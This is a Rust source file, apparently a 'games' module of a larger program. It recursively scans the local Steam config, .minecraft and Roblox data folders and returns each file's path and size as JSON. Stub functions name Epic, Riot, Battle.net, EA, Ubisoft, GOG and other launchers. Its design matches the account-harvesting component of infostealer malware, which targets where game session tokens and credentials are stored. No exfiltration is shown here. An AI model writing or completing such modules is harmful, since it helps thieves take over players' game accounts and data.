// src/modules/games.rs
use serde_json::{json, Value};
use std::fs;

fn scan_dir(root: &str) -> Value {
    let mut out = vec![];
    fn walk(dir: &std::path::Path, out: &mut Vec<Value>) {
        if let Ok(rd) = fs::read_dir(dir) {
            for e in rd.flatten() {
                let p = e.path();
                if p.is_dir() { walk(&p, out); }
                else if let Ok(d) = fs::read(&p) {
                    out.push(json!({"path": p.to_string_lossy(), "size": d.len()}));
                }
            }
        }
    }
    walk(std::path::Path::new(root), &mut out);
    json!({"files": out})
}

pub fn steam() -> Value {
    let base = dirs::data_local_dir().map(|p| p.join("Steam").join("config"));
    match base { Some(p) if p.is_dir() => scan_dir(&p.to_string_lossy()), _ => json!({"files": []}) }
}
pub fn epic() -> Value { json!({"files": []}) }
pub fn riot() -> Value { json!({"files": []}) }
pub fn battlenet() -> Value { json!({"files": []}) }
pub fn origin() -> Value { json!({"files": []}) }
pub fn ea() -> Value { json!({"files": []}) }
pub fn ubisoft() -> Value { json!({"files": []}) }
pub fn gog() -> Value { json!({"files": []}) }
pub fn minecraft() -> Value {
    let base = dirs::data_dir().map(|p| p.join(".minecraft"));
    match base { Some(p) if p.is_dir() => scan_dir(&p.to_string_lossy()), _ => json!({"files": []}) }
}
pub fn roblox() -> Value {
    let base = dirs::data_local_dir().map(|p| p.join("Roblox"));
    match base { Some(p) if p.is_dir() => scan_dir(&p.to_string_lossy()), _ => json!({"files": []}) }
}
pub fn all() -> Value {
    json!({"steam": steam(), "minecraft": minecraft(), "roblox": roblox()})
}
